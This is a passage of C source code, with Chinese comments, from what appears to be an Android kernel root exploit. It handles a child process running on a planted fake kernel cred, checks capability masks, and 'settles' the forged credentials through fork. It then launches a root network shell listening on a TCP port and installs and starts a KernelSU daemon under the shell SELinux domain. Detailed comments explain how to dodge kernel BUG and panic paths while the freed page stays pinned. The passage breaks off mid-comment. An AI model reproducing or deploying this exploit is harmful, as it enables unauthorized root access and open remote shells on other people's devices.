    size_t used = 0;
    int rc = 0, st = 0;
    struct timespec t0, tn;

    if (outsz == 0) return -1;
    out[0] = 0;
    if (pipe(pfd) != 0) return -1;
    p = fork();
    if (p < 0) { close(pfd[0]); close(pfd[1]); return -1; }
    if (p == 0) {
        int dn = open("/dev/null", O_RDONLY);
        sigset_t none;
        setpgid(0, 0);
        /* cred_child 用 sigfillset 屏蔽了所有信号，fork 出来的孩子会继承；
         * --version 只是打印，但 ksud 本体要正常收 SIGCHLD/TERM。 */
        sigemptyset(&none);
        sigprocmask(SIG_SETMASK, &none, NULL);
        close(pfd[0]);
        if (dn >= 0) { dup2(dn, STDIN_FILENO); if (dn > 2) close(dn); }
        dup2(pfd[1], STDOUT_FILENO);
        dup2(pfd[1], STDERR_FILENO);
        if (pfd[1] > 2) close(pfd[1]);
        execv(path, argv);
        _exit(127);
    }
    close(pfd[1]);
    clock_gettime(CLOCK_MONOTONIC, &t0);
    for (;;) {
        struct pollfd q;
        int pr;
        long ms;
        q.fd = pfd[0]; q.events = POLLIN; q.revents = 0;
        pr = poll(&q, 1, 200);
        clock_gettime(CLOCK_MONOTONIC, &tn);
        ms = (tn.tv_sec - t0.tv_sec) * 1000
           + (tn.tv_nsec - t0.tv_nsec) / 1000000;
        if (pr > 0) {
            ssize_t n = read(pfd[0], out + used, outsz - 1 - used);
            if (n > 0) {
                used += (size_t)n;
                out[used] = 0;
                if (used >= outsz - 1) break;
                continue;
            }
            if (n == 0) break;                  /* EOF：子进程关了 fd */
            if (errno == EINTR) continue;
            break;
        }
        if (ms > timeout_ms) { rc = -2; break; }
    }
    close(pfd[0]);
    if (rc == -2) kill(p, SIGKILL);
    /* 收尸：cred_child 里 wait 自己的孙进程是安全的（孙进程的
     * posix_cputimers 树是 fork 时新建的，没被写原语碰过）。 */
    for (int i = 0; i < 40; i++) {
        pid_t w = waitpid(p, &st, WNOHANG);
        if (w == p) break;
        if (w < 0 && errno == ECHILD) break;
        usleep(20000);
    }
    return rc;
}

#pragma GCC diagnostic push
#pragma GCC diagnostic ignored "-Wformat-truncation"
/* 从 `pm path` / `cmd package path` 的输出里取出 apk 所在目录。
 * 输出形态（split apk 会多行，目录都是同一个）：
 *     package:/data/app/~~xxx==/com.sukisu.nova-yyy==/base.apk */
static int ksu_parse_pm_out(const char *buf, char *dir, size_t dirsz)
{
    const char *p = buf;

    while ((p = strstr(p, "package:")) != NULL) {
        const char *e;
        char line[512];
        size_t n;
        char *sl;

        p += 8;
        e = p;
        while (*e && *e != '\n') e++;
        n = (size_t)(e - p);
        while (n && (p[n - 1] == '\r' || p[n - 1] == ' ' || p[n - 1] == '\t')) n--;
        if (n == 0 || n >= sizeof(line)) continue;
        memcpy(line, p, n);
        line[n] = 0;
        sl = strrchr(line, '/');
        if (!sl || sl == line) continue;
        *sl = 0;
        if (line[0] != '/') continue;
        snprintf(dir, dirsz, "%s", line);
        return 0;
    }
    return -1;
}

/* 问 PackageManager 要 apk 目录。`cmd` 是 native 二进制（直接 binder），
 * 不经过 zygote，比 `pm`（sh 脚本套 app_process）稳，先试它。
 * 输出形态（split apk 会多行，目录都是同一个）：
 *     package:/data/app/~~xx==/com.sukisu.nova-yy==/base.apk
 * 返回 0 成功。 */
static int ksu_pm_apkdir(const char *pkg, char *dir, size_t dirsz)
{
    static const char *const try[][4] = {
        { "/system/bin/cmd", "cmd", "package path" },
        { "/system/bin/pm",  "pm",  "path" },
    };
    char out[1024];

    for (int i = 0; i < 2; i++) {
        char *av[6];                     /* cmd + package + path + pkg + NULL */
        char sub[16];
        const char *sp;
        char *saveptr = NULL;
        int ai = 0;

        if (access(try[i][0], X_OK) != 0) continue;
        av[ai++] = (char *)try[i][1];
        /* "package path" 是两个 argv，用空格拆开 */
        snprintf(sub, sizeof(sub), "%s", try[i][2]);
        for (sp = strtok_r(sub, " ", &saveptr); sp;
             sp = strtok_r(NULL, " ", &saveptr)) {
            if (ai >= 4) break;
            av[ai++] = (char *)sp;
        }
        av[ai++] = (char *)pkg;
        av[ai] = NULL;
        out[0] = 0;
        if (exec_capture(try[i][0], av, out, sizeof(out), 8000) != 0) continue;
        if (ksu_parse_pm_out(out, dir, dirsz) == 0) return 0;
    }
    return -1;
}
#pragma GCC diagnostic pop

/* 定位 KernelSU 系管理器的 ksud：
 * 对候选包（--set-kernelsu 指定时只查它，否则按 g_ksu_pkgs 顺序）
 * 用 pm path 找 APK 目录，扫 lib/arm64-v8a、lib/arm64、lib 下所有 .so，
 * 体积 > 5MB 的那个就是 ksud 本体（libksud.so 等，多个取最大）。
 * 定位不需要 root；复制 /data/adb/ksud + 启动留到提权后由 cred_child 做。 */
static void ksud_locate(void)
{
    static const char *const lib_dirs[] = {
        "lib/arm64-v8a", "lib/arm64", "lib",
    };
    int n_cand = g_set_kernelsu[0] ? 1 : KSU_PKG_N;
    int n_hit = 0;

    g_ksud_found = 0;
    g_ksud_src[0] = 0;
    g_ksud_pkg[0] = 0;

    for (int c = 0; c < n_cand; c++) {
        const char *pkg = g_set_kernelsu[0] ? g_set_kernelsu : g_ksu_pkgs[c];
        char dir[512], best[768] = "";
        off_t best_sz = 0;
        struct stat st;

        if (ksu_pm_apkdir(pkg, dir, sizeof(dir)) != 0) {
            LOG_V1("[ksud] %s：pm path 没找到（未安装）", pkg);
            continue;
        }
        for (unsigned int d = 0; d < sizeof(lib_dirs) / sizeof(lib_dirs[0]); d++) {
            char ldir[640];
            DIR *dd;
            struct dirent *de;
            snprintf(ldir, sizeof(ldir), "%s/%s", dir, lib_dirs[d]);
            dd = opendir(ldir);
            if (!dd) continue;
            while ((de = readdir(dd))) {
                size_t ln = strlen(de->d_name);
                char so[768];
                if (ln < 4 || strcmp(de->d_name + ln - 3, ".so") != 0) continue;
                snprintf(so, sizeof(so), "%s/%s", ldir, de->d_name);
                if (stat(so, &st) != 0 || !S_ISREG(st.st_mode)) continue;
                if (st.st_size <= (off_t)5 * 1024 * 1024) continue;
                if (st.st_size > best_sz) {
                    best_sz = st.st_size;
                    snprintf(best, sizeof(best), "%s", so);
                }
            }
            closedir(dd);
        }
        if (!best[0]) {
            LOG_V1("[ksud] %s：lib 下没找到 >5MB 的 .so", pkg);
            continue;
        }
        n_hit++;
        if (!g_ksud_found) {
            g_ksud_found = 1;
            snprintf(g_ksud_pkg, sizeof(g_ksud_pkg), "%s", pkg);
            snprintf(g_ksud_src, sizeof(g_ksud_src), "%s", best);
            LOG_OK("[ksud] 找到 %s：%s（%.2f MB，>5MB → ksud）",
                   pkg, best, (double)best_sz / 1048576.0);
        }
    }
    if (g_set_kernelsu[0]) {
        if (!g_ksud_found)
            LOG_WARN("[ksud] --set-kernelsu %s：未找到可用的 ksud"
                     "（未安装，或 lib 下没有 >5MB 的 so）", g_set_kernelsu);
    } else if (n_hit > 1) {
        LOG_WARN("[ksud] 检测到 %d 个 KernelSU 管理器，默认用 %s；"
                 "可用 --set-kernelsu <包名> 指定", n_hit, g_ksud_pkg);
    } else if (!g_ksud_found) {
        LOG_V1("[ksud] 本机未装受支持的 KernelSU 管理器（%s 等）", g_ksu_pkgs[0]);
    }
}

/* cred_child 专用：写一个 sysctl。不能复用主进程的 sysctl_write_int()，
 * 那个定义在后面，而且带主进程的 g_ 状态。 */
static int pat_write(const char *path, const char *val)
{
    size_t n = strlen(val);
    int fd = open(path, O_WRONLY);
    if (fd < 0) return -1;
    if (write(fd, val, n) != (ssize_t)n) { close(fd); return -1; }
    close(fd);
    return 0;
}

static int sysctl_read_int(const char *path, int *out);   /* 见 §sysctl_read_int */

/* cred_child 在自己上下文里读 /proc/self/status，作为 capget 的交叉验证。
 * 必须在 cred_child 里读：主进程 uid=2000 读 uid=0 目标的 Cap* 行会被
 * ptrace_may_access 拒；而 cred_child 读自己没有这个问题。
 * 只做只读解析，不改任何状态，失败就留零值由调用方判 have_*。 */
static void read_self_status(struct self_status_dump *d)
{
    char line[256];
    FILE *f = fopen("/proc/self/status", "r");
    if (!f) return;
    memset(d, 0, sizeof(*d));
    while (fgets(line, sizeof(line), f)) {
        unsigned long long t = 0;
        if (!strncmp(line, "Uid:", 4))
            d->have_uid = (sscanf(line + 4, "%u %u %u %u",
                          &d->uid[0], &d->uid[1], &d->uid[2], &d->uid[3]) == 4);
        else if (!strncmp(line, "Gid:", 4))
            d->have_gid = (sscanf(line + 4, "%u %u %u %u",
                          &d->gid[0], &d->gid[1], &d->gid[2], &d->gid[3]) == 4);
        else if (!strncmp(line, "CapInh:", 7)) {
            if (sscanf(line + 7, "%llx", (unsigned long long *)&t) == 1)
                { d->cap[0] = t; d->have_cap++; }
        } else if (!strncmp(line, "CapPrm:", 7)) {
            if (sscanf(line + 7, "%llx", (unsigned long long *)&t) == 1)
                { d->cap[1] = t; d->have_cap++; }
        } else if (!strncmp(line, "CapEff:", 7)) {
            if (sscanf(line + 7, "%llx", (unsigned long long *)&t) == 1)
                { d->cap[2] = t; d->have_cap++; }
        } else if (!strncmp(line, "CapBnd:", 7)) {
            if (sscanf(line + 7, "%llx", (unsigned long long *)&t) == 1)
                { d->cap[3] = t; d->have_cap++; }
        } else if (!strncmp(line, "CapAmb:", 7)) {
            if (sscanf(line + 7, "%llx", (unsigned long long *)&t) == 1)
                { d->cap[4] = t; d->have_cap++; }
        }
    }
    fclose(f);
}

static void cred_child(void)
{
    sigset_t block;
    setpgid(0, 0);
    set_proc_name("cred");
    /* 父进程是 g_pin 的唯一持有者：它一死，那些 fd 全被内核关掉、页回
     * buddy，而本 task 的 ->cred 可能正指着其中一块。留一个活着的悬垂
     * cred 比崩更脏 —— 谁把那块页拿去用，谁就在 cred+120 读到 0，
     * selinux_capget 立刻 NULL+4。父死即死，把悬垂引用一起清零。
     * SIGKILL 不可屏蔽，下面 sigprocmask 全屏蔽也挡不住它。 */
    prctl(PR_SET_PDEATHSIG, SIGKILL);
    if (getppid() == 1) _exit(0);   /* 设置之前父就已经死了，别漏 */
    /* trace 只读 cpu0，capset 必须在这个 CPU 上发生。 */
    if (pin_cpu(0))
        STAGE_LOG("警告：pin_cpu 失败 errno=%d", errno);
    sigfillset(&block);
    sigprocmask(SIG_BLOCK, &block, NULL);
    if (g_wake[1] >= 0) close(g_wake[1]);
    if (g_report[0] >= 0) close(g_report[0]);
    g_wake[1] = g_report[0] = -1;

    /* 不锁页的话，回填页可能被再次回收，cred 读回来还是原来的 uid=2000。
     * Android 把 RLIMIT_MEMLOCK 的硬限压在 64 KB，普通 app 提不上去
     * （EPERM），mlockall 就必然 ENOMEM。这只影响 daemon 阶段的保险：
     * 回填页真正的引用在 socket 的 skb 上，socket 不关页就不会回收，
     * 所以锁页失败不阻断流程，也不影响 cred 地址探测。 */
    {
        struct rlimit rl = { RLIM_INFINITY, RLIM_INFINITY };
        if (setrlimit(RLIMIT_MEMLOCK, &rl))
            LOG_V2("[cred_child] RLIMIT_MEMLOCK 无法提高 errno=%d（Android 硬限）",
                   errno);
    }
    if (mlockall(MCL_CURRENT | MCL_FUTURE))
        LOG_V2("[cred_child] mlockall 失败 errno=%d（靠 socket 引用钉页）", errno);

    STAGE_LOG("等待中 pid=%d", (int)getpid());
    for (;;) {
        unsigned char go;
        char msg[96];
        ssize_t nr = read(g_wake[0], &go, 1);
        if (nr != 1) {
            /* 父进程死后 pipe 到 EOF，read 立即返回 0；若原样 continue，
             * 这里就变成满核空转，且留一个 cred 悬垂的活进程（与 PDEATHSIG
             * 是同一个漏洞）。只有被信号打断才重试；EOF/EPIPE 一律退出。
             * 判据必须用 read 的返回值，不能用 errno —— EOF 时 errno 是
             * 上次的残留值，恰好是 EINTR 就会误判成重试继续空转。 */
            if (g_daemon_mode) {
                /* 守护形态：0xAA 已关掉 g_wake[0] 并置位本标志，这次 read
                 * 失败是预期的（fd 已关）。setsid + stdio 指向 /dev/null +
                 * 永远 pause()，cred 指向回填页时不再做任何有意义 syscall，
                 * 每次页错误都是让内核踩已释放内存的机会。 */
                STAGE_LOG("daemon mode：钉住页面");
                log_sync();
                setsid();
                close(STDIN_FILENO); close(STDOUT_FILENO); close(STDERR_FILENO);
                open("/dev/null", O_RDONLY);
                open("/dev/null", O_WRONLY);
                open("/dev/null", O_WRONLY);
                for (;;) pause();
            }
            /* 非守护态读失败 = 父进程没了（EOF）或通道坏。只有 EINTR 才
             * 重试；EOF/EPIPE/其余错误一律退出，避免满核空转 + 悬垂 cred。
             * 判据用 nr 而非 errno：EOF 时 errno 是残留值，恰好是 EINTR 会
             * 被误判成重试、继续空转。 */
            if (nr < 0 && errno == EINTR) continue;
            _exit(0);
        }
        if (go == 0xAA) {
            const char *ack = "daemon\n";
            ssize_t w = write(g_report[1], ack, strlen(ack));
            (void)w;
            close(g_wake[0]); close(g_report[1]);
            g_daemon_mode = 1;
            continue;
        }
        /* netshell spawn 前统一确认域：正常路径 settle 子进程已经切过，
         * 这里只兜两种情况 —— 残血模式（E1 只清零 uid、E3 被门控跳过，
         * cred_child 域还是 app 域）和 settle 切域失败。 */
        if (go == CRED_NETSHELL_CMD || go == CRED_KSUD_CMD) {
            if (ensure_shell_domain() != 0)
                STAGE_LOG("SELinux 域仍非 shell，spawn 出来的进程可能注册不上服务");
        }
        if (go == CRED_CAPSET_CMD) {
            /* 只为让父进程抓到 cred_jar 的分配地址；不改任何权限。 */
            struct cred_cap_hdr hdr = { CAP_VERSION_3, 0 };
            struct cred_cap_data data[2] = { { 0, 0, 0 }, { 0, 0, 0 } };
            long rc = syscall(SYS_capset, &hdr, data);
            int saved = errno;
            char ack[48];
            snprintf(ack, sizeof(ack), "cap rc=%ld errno=%d\n", rc, saved);
            {
                ssize_t w = write(g_report[1], ack, strlen(ack));
                (void)w;
            }
            STAGE_LOG("%s", ack);
            continue;
        }
        if (go == CRED_NETSHELL_CMD) {
            /* 与 --exec 同款：cred_child(uid=0) fork 出的子进程继承已清零的
             * cred，exec 自身 --root-shell 进入纯 TCP 监听模式。绕开 rootd
             * 的 AF_UNIX socket（该 socket 在部分机型 bind 失败，导致
             * rootd_exec connect 拿到 rc=-1、netshell 始终拉不起来）。
             * 子进程必须 setsid 脱离，std io 指向 /dev/null 免占终端。 */
            const char *ack = "netshell forked\n";
            pid_t np = fork();
            if (np == 0) {
                char port[32], path[512];
                int fd;
                setsid();
                setpgid(0, 0);
                snprintf(path, sizeof(path), "%s", g_self_path);
                snprintf(port, sizeof(port), "%d", g_netshell_port);
                fd = open("/dev/null", O_RDONLY);
                if (fd >= 0) { dup2(fd, STDIN_FILENO); if (fd > 2) close(fd); }
                char npath[320];
                log_path(npath, sizeof(npath), "98260-netshell.log");
                fd = open(npath,
                          O_WRONLY | O_CREAT | O_APPEND | O_CLOEXEC, 0644);
                if (fd >= 0) {
                    dup2(fd, STDOUT_FILENO);
                    dup2(fd, STDERR_FILENO);
                    if (fd > 2) close(fd);
                }
                execl(path, "exploit-netsh", "--root-shell", "--netshell-port", port,
                      (char *)NULL);
                _exit(127);
            }
            if (np < 0) ack = "netshell fork failed\n";
            else STAGE_LOG("已 fork netshell pid=%d port=%d",
                           (int)np, g_netshell_port);
            {
                ssize_t w = write(g_report[1], ack, strlen(ack));
                (void)w;
            }
            continue;
        }
        if (go == CRED_KSUD_CMD) {
            /* 提权后自动拉起 KernelSU：把定位到的 >5MB so（ksud 本体）
             * 复制到 /data/adb/ksud + chmod 0755，再 double-fork 孙进程以
             * shell 域 exec `/data/adb/ksud late-load --package-name <pkg>`。
             * 中间层 _exit 由 cred_child 回收，真正 exec 的孙进程父已死、
             * 由 init 收尸，不给命令循环留僵尸。
 * 注意：ksud 自己一进 run() 就 daemonize() + reset_std() 把 stdio 全切到
 * /dev/null，日志走 android_logger → logcat（tag "KernelSU"），不会写进
 * 本重定向文件；98260-ksud.log 只兜底我们 exec 前的启动记录和 exec 失败。 */
            char kack[192];
            char cbuf[65536];
            int src = -1, dst = -1, copy_ok = -1, ce = 0;

            if (!g_ksud_found || !g_ksud_src[0]) {
                snprintf(kack, sizeof(kack), "ksud not located\n");
                goto ksud_ack;
            }
            src = open(g_ksud_src, O_RDONLY | O_CLOEXEC);
            if (src < 0) { ce = errno; goto ksud_copy_fail; }
            (void)mkdir("/data/adb", 0755);
            dst = open("/data/adb/ksud",
                       O_WRONLY | O_CREAT | O_TRUNC | O_CLOEXEC, 0755);
            if (dst < 0) { ce = errno; goto ksud_copy_fail; }
            copy_ok = 0;
            for (;;) {
                ssize_t rn = read(src, cbuf, sizeof(cbuf));
                if (rn < 0) { copy_ok = -1; ce = errno; break; }
                if (rn == 0) break;
                {
                    ssize_t off = 0;
                    while (off < rn) {
                        ssize_t wn = write(dst, cbuf + off, (size_t)(rn - off));
                        if (wn <= 0) { copy_ok = -1; ce = errno; break; }
                        off += wn;
                    }
                }
                if (copy_ok != 0) break;
            }
            close(dst); dst = -1;
            close(src); src = -1;
            if (copy_ok == 0) {
                if (chown("/data/adb/ksud", 0, 0) != 0) { /* best effort */ }
                if (chmod("/data/adb/ksud", 0755) != 0) {
                    copy_ok = -1; ce = errno;
                }
            }
            if (copy_ok != 0) {
ksud_copy_fail:
                if (dst >= 0) close(dst);
                if (src >= 0) close(src);
                snprintf(kack, sizeof(kack), "ksud copy failed errno=%d (%s)\n",
                         ce, strerror(ce));
                STAGE_LOG("[ksud] %s", kack);
                goto ksud_ack;
            }
            {
                pid_t kp = fork();
                if (kp == 0) {
                    pid_t mid = fork();
                    if (mid > 0) _exit(0);
                    if (mid < 0) _exit(127);
                    {
                        int fd;
                        setsid();
                        setpgid(0, 0);
                        if (g_report[1] >= 0) close(g_report[1]);
                        if (g_wake[0] >= 0) close(g_wake[0]);
                        fd = open("/dev/null", O_RDONLY);
                        if (fd >= 0) { dup2(fd, STDIN_FILENO); if (fd > 2) close(fd); }
                        char kpath[320];
                        log_path(kpath, sizeof(kpath), "98260-ksud.log");
                        fd = open(kpath,
                                  O_WRONLY | O_CREAT | O_APPEND | O_CLOEXEC, 0644);
                        if (fd >= 0) {
                            dup2(fd, STDOUT_FILENO);
                            dup2(fd, STDERR_FILENO);
                            if (fd > 2) close(fd);
                        }
                        dprintf(STDERR_FILENO,
                                "[98260] exec /data/adb/ksud late-load "
                                "--package-name %s（ksud 会 daemonize 并把 stdio "
                                "切到 /dev/null，真实日志见 logcat -s KernelSU）\n",
                                g_ksud_pkg);
                        /* 本次 exec 切到 shell 域（/proc/self/attr/exec 只影响 exec） */
                        fd = open("/proc/self/attr/exec", O_WRONLY | O_CLOEXEC);
                        if (fd >= 0) {
                            ssize_t iw = write(fd, "u:r:shell:s0", 12);
                            (void)iw;
                            close(fd);
                        }
                        execl("/data/adb/ksud", "ksud", "late-load",
                              "--package-name", g_ksud_pkg, (char *)NULL);
                        dprintf(STDERR_FILENO,
                                "exec /data/adb/ksud failed errno=%d (%s)\n",
                                errno, strerror(errno));
                        _exit(127);
                    }
                }
                if (kp > 0) {
                    int kst = 0;
                    waitpid(kp, &kst, 0);   /* 只回收中间层，微秒级 */
                    snprintf(kack, sizeof(kack), "ksud launched pid=%d pkg=%s\n",
                             (int)kp, g_ksud_pkg);
                    STAGE_LOG("[ksud] 已启动：%s late-load --package-name %s",
                              "/data/adb/ksud", g_ksud_pkg);
                } else {
                    snprintf(kack, sizeof(kack), "ksud fork failed errno=%d\n", errno);
                }
            }
ksud_ack:
            {
                ssize_t w = write(g_report[1], kack, strlen(kack));
                (void)w;
            }
            continue;
        }
        if (go == CRED_UID_CMD) {
            char ack[64];
            snprintf(ack, sizeof(ack), "uid=%u euid=%u\n", getuid(), geteuid());
            {
                ssize_t w = write(g_report[1], ack, strlen(ack));
                (void)w;
            }
            continue;
        }
        if (go == CRED_STATUS_CMD) {
            /* 判据换成 PR_CAPBSET_READ。原因：capget 读的不是我们改的那份
             * cred。
             *
             * 6.1 的路径是
             *   __arm64_sys_capget → cap_get_target_pid(pid=0)
             *     → security_capget(current) → cap_capget()
             *     → __task_cred(task)          # 宏定义 = task->real_cred
             * 而 plant 只写 task->cred。real_cred 始终是 E1 那份真 cred
             * （eff=0），所以 **settle 之前 capget 恒 0**。拿它当判据，
             * 四轮必然全判「plant 未生效」，settle 永远不会被调用 ——
             * 这就是之前 E3 反复白跑的真因。
             *
             * /proc/self/status 的 Cap* 走 get_task_cred()，同样落到
             * __task_cred → real_cred，也恒 0，只能当交叉验证。
             *
             * 唯一免权限、不过 LSM、不分配、且读 subjective cred 的读点是
             * prctl：
             *   cap_task_prctl: return !!cap_raised(current_cred()->cap_bset, arg2)
             * 它读 current->cred->cap_bset —— 正是 pattern 里写 cap 掩码的那
             * 一格，也正好是 exec 之后 cap 能不能留下来的那一格。真 cred
             * 的 bset 是 shell 的 0x8000c0（无 bit16），坏页是零/垃圾，只有
             * plant 成功的假页 bset 含 bit16。SELinux 在 6.1 没有 task_prctl
             * hook，这条路径不碰 blob，坏页也不会自爆。 */
            char ack[768];
            struct self_status_dump sd;
            uid_t au = 0, ae = 0, as = 0;
            gid_t ag = 0, eg = 0, sg = 0;
            int have_res = 1, poll_ok = 0, poll_n = 0, poll_lat = -1;
            int bset = 0;
            struct timespec nap;

            nap.tv_sec = 0; nap.tv_nsec = 1000000;   /* 1ms/轮 */
            for (int i = 0; i < 100; i++) {           /* 上限 100ms */
                uid_t ru = 0, re = 0, rs = 0;
                gid_t rg = 0, rge = 0, rsg = 0;
                int bs;
                if (syscall(SYS_getresuid, &ru, &re, &rs) != 0) {
                    ru = getuid(); re = geteuid();
                    rs = (uid_t)-1; have_res = 0;
                }
                if (syscall(SYS_getresgid, &rg, &rge, &rsg) != 0) {
                    rg = getgid(); rge = getegid();
                    rsg = (gid_t)-1; have_res = 0;
                }
                au = ru; ae = re; as = rs;
                ag = rg; eg = rge; sg = rsg;
                poll_n = i + 1;
                /* 1 = bset 里有 CAP_SYS_MODULE；0 = 没有；负数 = 出错（当成没有）。 */
                bs = prctl(PR_CAPBSET_READ, CAP_SYS_MODULE_NUM, 0, 0, 0);
                if (bs > 0) {
                    bset = 1; poll_ok = 1; poll_lat = i;
                    break;
                }
                nanosleep(&nap, NULL);
            }
            /* 慢操作挪到最后：/proc/self/status 只做交叉验证，不参与判据。
             * 它读的是 fopen 那一刻的 cred，可能与上面主字段不同时刻——
             * 这正是此前「status 说真 cred、getuid 说假页」打架的来源。 */
            read_self_status(&sd);
            snprintf(ack, sizeof(ack),
                     "status rc=0 errno=0 uid=%u gid=%u euid=%u CapEff=%#llx"
                     " atom=%u,%u,%u,%u/%u,%u,%u,%u"
                     " poll=%d,%d,%d,%d"
                     " bset=%d"
                     " self=%d,%d,%d/%u,%u,%u,%u/%u,%u,%u,%u/"
                     "%llx,%llx,%llx,%llx,%llx\n",
                     (unsigned)au, (unsigned)ag, (unsigned)ae,
                     /* CapEff 恒 0 是设计：capget 读 real_cred，settle 之前
                      * 永远看不到假页里的 cap，这里干脆不读、也不假装读过。
                      * settle 换成正规 cred 之后 capget 才第一次能读到落袋掩码。 */
                     0ULL,
                     /* atom：getresuid 只有 real/eff/saved，第 4 格填 ~0u
                      * 表示「无 fsuid 通道」，不再重复 saved 冒充 filesystem */
                     (unsigned)au, (unsigned)ae, (unsigned)as, 0xffffffffu,
                     (unsigned)ag, (unsigned)eg, (unsigned)sg, 0xffffffffu,
                     /* poll=have_res,poll_ok,poll_n,poll_lat */
                     have_res, poll_ok, poll_n, poll_lat,
                     /* bset=prctl(PR_CAPBSET_READ, CAP_SYS_MODULE)，plant 唯一判据 */
                     bset,
                     sd.have_uid, sd.have_gid, sd.have_cap,
                     sd.uid[0], sd.uid[1], sd.uid[2], sd.uid[3],
                     sd.gid[0], sd.gid[1], sd.gid[2], sd.gid[3],
                     (unsigned long long)sd.cap[0], (unsigned long long)sd.cap[1],
                     (unsigned long long)sd.cap[2], (unsigned long long)sd.cap[3],
                     (unsigned long long)sd.cap[4]);
            {
                ssize_t w = write(g_report[1], ack, strlen(ack));
                (void)w;
            }
            STAGE_LOG_V1("%s", ack);
            continue;
        }
        if (go == CRED_SETTLE_CMD) {
            /* 把「页内假 cred」交给一个 fork 出来的子进程去兑现。
             *
             * 为什么不能在自己身上 capset（08:44 那次 cred.c:459）：
             *   int commit_creds(struct cred *new) {
             *           const struct cred *old = task->real_cred;
             *           BUG_ON(task->cred != old);          // ← 就死在这
             * plant 只把 task->cred 换成了假页，real_cred 还是 E1 那份
             * 真 cred，两者永远不等。capset / setresuid / setresgid /
             * execve 最后都汇到 commit_creds，所以调参数躲不过去。
             *
             * 为什么 fork 出来的子进程可以：
             *   copy_creds() → prepare_creds()
             *           new = kmem_cache_alloc(cred_jar)    // 真 slab 对象
             *           memcpy(new, current->cred, ...)     // 假页内容照抄
             *           new->security = NULL;
             *           security_prepare_creds()            // 新 LSM blob
             *   p->cred = p->real_cred = get_cred(new);
             * 子进程从第一刻起 cred == real_cred，两个指针都指向 cred_jar
             * 正规对象，caps/uid/bset 全是假页里那套 cap 掩码 —— 也就是说
             * 「settle」这件事 fork 本身已经做完了。后面的 capset 只是把
             * eff/perm 再点一遍，setresgid/setresuid 把父槽写留下的 gid
             * 垃圾（&task->cred 的低 32 位）清回 0。
             *
             * 父进程必须退出：它身上仍是 cred != real_cred，之后任何
             * commit 都会 BUG；而且 pin 页最终会被主进程关掉，留着它就是
             * 一个悬垂 cred。命令循环交给子进程，新 pid 用回执里的
             * pid= 字段告诉主进程（主进程的 kill(pid,0) 活性检查靠它）。
             *
             * 注意子进程里 capset 的语义不变：cap_capset 的子集检查用
             * old = current_cred()（此刻是假页的副本，permitted=g_cap_mask），
             * g_cap_mask ⊆ g_cap_mask 成立（三种模式无论哪个都是相等关系）。
             * security_capset 仍走 selinux_capset，依赖假 blob 里那对合法
             * SID（我们填的 SECINITSID_KERNEL）。 */
            if (g_settle_done) {
                char ack[] = "settled rc=-1 errno=17 uid=0 gid=0 CapEff=0"
                             " bset=0 fix=-1,-1 already\n";
                ssize_t w = write(g_report[1], ack, strlen(ack));
                (void)w;
                STAGE_LOG("%s", ack);
                continue;
            }
            {
                pid_t sp = fork();
                if (sp < 0) {
                    char ack[128];
                    int e = errno;
                    snprintf(ack, sizeof(ack),
                             "settled rc=-1 errno=%d uid=0 gid=0 CapEff=0"
                             " bset=0 fix=-1,-1 fork-failed\n", e);
                    {
                        ssize_t w = write(g_report[1], ack, strlen(ack));
                        (void)w;
                    }
                    STAGE_LOG("%s", ack);
                    continue;
                }
                if (sp > 0) {
                    /* 父进程绝不能 _exit（11-29 09:14 那次 panic 的根因）。
                     *
                     * 它身上 cred(假页, usage=0) != real_cred(真 cred)，
                     * 任何 commit 都会撞 cred.c:459 的 BUG —— 这一点没变。
                     * 但 _exit 一样致命：exit_creds() 会
                     *     put_cred(real_cred);   // 真对象 2->1，泄漏
                     *     put_cred(cred);         // 假页 0->-1
                     * 假页的 usage 从 0 变成 **-1**。自己这一笔不会触发
                     * __put_cred（dec_and_test(0) 得 -1 ≠ 0），可只要之后
                     * 有任何路径让这块页的 usage 先回到 1 再落回 0
                     * （任何把 task->cred 当"正常 cred"去 put 的路径都算），
                     * __put_cred 就会把它排进 RCU 队列，回调里
                     *     Kernel panic - not syncing:
                     *     CRED: put_cred_rcu() sees ... with usage -1
                     * 就是 09:14 那次的形状：PC 在 put_cred_rcu+0xb8，
                     * 栈是 rcu_do_batch -> rcu_core -> rcu_core_si。
                     *
                     * 所以改成原地常驻：不 exit、不 commit、不 fork，只做
                     * 一件事 —— 让假页的 usage 永远停在 0。它同时还持有
                     * g_pin 里那几对 socket fd（fork 继承来的），等于给
                     * 假页所在的 skb 页再加一道锁：即使 settle 子进程后来
                     * 的 daemon 被 lmkd 杀掉，页也不会回 buddy。
                     *
                     * pause 期间唯一的死法是 SIGKILL（lmkd 挑中它），所以
                     * 日志里要留一行，出问题时能从 pid 反查是谁杀的。 */
                    STAGE_LOG_V1("settle 交给子进程 pid=%d，父进程原地常驻"
                                 "（不 exit、不 put 假页：exit 会把 usage 打成"
                                 "-1，RCU 回调必 panic）", (int)sp);
                    log_sync();
                    /* 关键：先解掉 cred_child 入口设的 PDEATHSIG。
                     * 主进程一退出，SIGKILL 就会落到本进程头上，_exit 时
                     * exit_creds() 照样把假页 put 成 -1 —— 等于白改。
                     * pause 常驻的代价只是多一个空进程，换来"假页 usage
                     * 永远停在 0"。 */
                    prctl(PR_SET_PDEATHSIG, 0);
                    signal(SIGINT, SIG_IGN);
                    signal(SIGTERM, SIG_IGN);
                    signal(SIGHUP, SIG_IGN);
                    signal(SIGPIPE, SIG_IGN);
                    signal(SIGQUIT, SIG_IGN);
                    for (;;) pause();
                }
                setpgid(0, 0);
                set_proc_name("settle");
            }
            g_settle_done = 1;
            struct cred_cap_hdr hdr = { CAP_VERSION_3, 0 };
            struct cred_cap_data data[2] = { { 0, 0, 0 }, { 0, 0, 0 } };
            unsigned long long after = 0;
            long rc;
            int bset = 0;
            char ack[192];

            /* 按 g_cap_mask 拆成两个 32 位半字：默认 FULLCAP 要带上
             * bit32..40（CAP_SYSLOG..CHECKPOINT_RESTORE），data[1]=0x1ff；
             * --low-cap 时 data[1]=0。否则 capset 会把高半字清成 0，
             * 和 pattern 里写进 bset 的值不一致。 */
            data[0].effective = data[0].permitted = (uint32_t)(g_cap_mask & 0xffffffffu);
            data[1].effective = data[1].permitted = (uint32_t)(g_cap_mask >> 32);
            data[0].inheritable = data[1].inheritable = 0;
            hdr.version = CAP_VERSION_3;
            hdr.pid = 0;
            rc = syscall(SYS_capset, &hdr, data);
            {
                int saved = rc ? errno : 0;
                struct cred_cap_hdr h2 = { CAP_VERSION_3, 0 };
                struct cred_cap_data d2[2] = { { 0, 0, 0 }, { 0, 0, 0 } };

                /* capset 成功后 commit_creds() 把 real_cred 和 cred 一起换成
